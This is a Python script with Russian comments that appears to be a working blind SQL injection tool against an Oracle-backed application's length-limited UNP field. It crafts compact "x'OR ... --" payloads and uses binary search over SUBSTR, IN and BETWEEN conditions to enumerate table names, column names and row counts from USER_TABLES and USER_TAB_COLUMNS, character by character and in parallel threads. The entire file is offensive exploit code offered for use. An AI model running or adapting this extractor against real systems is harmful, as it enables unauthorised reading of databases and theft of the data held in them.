"""Извлечение данных F-14 через слепой канал с учётом лимита payload.

Приложение принимает в поле УНП не больше 100 байт, поэтому условие
вмещается в ~90 символов. Отсюда ограничения на извлечение:

  * длинные подзапросы не помещаются — словарь берётся точечно,
    условия собираются компактно (`SUBSTR(...) IN (...)`, `BETWEEN`);
  * списки `IN` урезаются по месту, размер подбирается по месту;
  * извлечение строки идёт посимвольно с бинарным сужением кандидата.

    python3 schema.py tables              — имена таблиц схемы
    python3 schema.py tables-with-unp     — таблицы, где есть колонка UNP
    python3 schema.py columns ТАБЛИЦА     — колонки таблицы
    python3 schema.py rows ТАБЛИЦА        — число строк в таблице
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from extract import DATA, probe_payload  # noqa: E402

LIMIT = 100
# Пробел после кавычки не обязателен: "x'OR (условие) --" — на байт короче,
# и условие на 1 символ длиннее помещается в лимит поля.
PREFIX = "x'OR "
SUFFIX = " --"
LETTERS = [chr(c) for c in range(ord('A'), ord('Z') + 1)]
DIGITS = [str(d) for d in range(10)]
EXTRA = ['_']


def build(cond):
    """Собрать payload и проверить, что он влезает в лимит приложения."""
    payload = PREFIX + cond + SUFFIX
    if len(payload) > LIMIT:
        raise ValueError('payload %d B > %d B: %s' % (len(payload), LIMIT, cond))
    return payload


def truth(cond):
    """True/False по условию (условие подставляется в рабочий шаблон)."""
    ok, elapsed, st, size = probe_payload(build(cond))
    return ok


def count_of(expr, lo=0, hi=1 << 22):
    """Целое значение выражения: двоичный поиск через BETWEEN."""
    while lo < hi:
        mid = (lo + hi) // 2
        if truth('(%s) BETWEEN %d AND %d' % (expr, lo, mid)):
            hi = mid
        else:
            lo = mid + 1
    return lo


def _fits(cond):
    try:
        build(cond)
        return True
    except ValueError:
        return False


def _chunk_size(inner, pos, candidates):
    """Сколько кандидатов влезает в один запрос."""
    size = len(candidates)
    while size > 1:
        if _fits(_chunk_cond(inner, pos, candidates[:size])):
            return size
        size //= 2
    return 1


def _chunk_cond(inner, pos, chunk):
    if len(chunk) == 1:
        return "SUBSTR(%s,%d,1)='%s'" % (inner, pos, chunk[0])
    return 'SUBSTR(%s,%d,1) IN (%s)' % (
        inner, pos, ','.join("'%s'" % c for c in chunk))


def _probe_chunk(inner, pos, chunk):
    return truth(_chunk_cond(inner, pos, chunk))


def char_at(inner, pos):
    """Символ в позиции pos выражения."""
    if not _fits(_chunk_cond(inner, pos, ['A'])):
        return None
    for alphabet in (LETTERS, DIGITS, EXTRA):
        size = _chunk_size(inner, pos, alphabet)
        for i in range(0, len(alphabet), size):
            chunk = alphabet[i:i + size]
            if not _probe_chunk(inner, pos, chunk):
                continue
            lo, hi = 0, len(chunk) - 1
            while lo < hi:
                mid = (lo + hi) // 2
                if _probe_chunk(inner, pos, chunk[lo:mid + 1]):
                    hi = mid
                else:
                    lo = mid + 1
            return chunk[lo]
    return None


def extract_string(inner, maxlen=32, workers=4):
    """Строка из скалярного подзапроса: позиции параллельно."""
    with ThreadPoolExecutor(max_workers=workers) as pool:
        chars = list(pool.map(lambda p: char_at(inner, p), range(1, maxlen + 1)))
    out = []
    for ch in chars:
        if ch is None:
            break
        out.append(ch)
    return ''.join(out)


def cmd_tables():
    """Имена таблиц схемы: по одному, нумерация через ROWNUM."""
    inner = "SELECT TABLE_NAME FROM USER_TABLES WHERE ROWNUM=%d"
    total = count_of('(SELECT COUNT(*) FROM USER_TABLES)')
    print('таблиц в схеме: %d' % total, flush=True)
    names = []
    for n in range(1, total + 1):
        name = extract_string('(%s)' % (inner % n), 30)
        names.append(name)
        print('  %2d. %s' % (n, name), flush=True)
    return names


def cmd_tables_with_unp():
    """Таблицы, в которых есть колонка UNP (колонка искомого запроса)."""
    count = count_of("(SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE COLUMN_NAME='UNP')")
    print('таблиц с колонкой UNP: %d' % count, flush=True)
    inner = ("SELECT MIN(TABLE_NAME) FROM USER_TAB_COLUMNS "
             "WHERE COLUMN_NAME='UNP'")
    name = extract_string('(%s)' % inner, 30)
    print('первая таблица с UNP: %s' % name)
    return count, name


def cmd_columns(table):
    """Колонки таблицы — по одной, фильтр по имени таблицы."""
    inner = ("SELECT COLUMN_NAME FROM USER_TAB_COLUMNS WHERE TABLE_NAME='%s'"
             % table.upper())
    total = count_of('(SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE TABLE_NAME=\'%s\')'
                     % table.upper())
    print('колонок в %s: %d' % (table, total), flush=True)
    cols = []
    for n in range(1, total + 1):
        col = extract_string('(SELECT COLUMN_NAME FROM (SELECT COLUMN_NAME FROM '
                              'USER_TAB_COLUMNS WHERE TABLE_NAME=\'%s\') WHERE ROWNUM=%d)'
                             % (table.upper(), n), 30)
        cols.append(col)
        print('  %2d. %s' % (n, col), flush=True)
    return cols


def cmd_rows(table):
    """Число строк в таблице."""
    expr = '(SELECT COUNT(*) FROM %s)' % table.upper()
    rows = count_of(expr, 0, 1 << 26)
    print('%s: %d строк' % (table, rows))
    return rows


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return
    cmd = sys.argv[1]
    if cmd == 'tables':
        cmd_tables()
    elif cmd == 'tables-with-unp':
        cmd_tables_with_unp()
    elif cmd == 'columns':
        cmd_columns(sys.argv[2])
    elif cmd == 'rows':
        cmd_rows(sys.argv[2])
    else:
        print(__doc__)


if __name__ == '__main__':
    main()
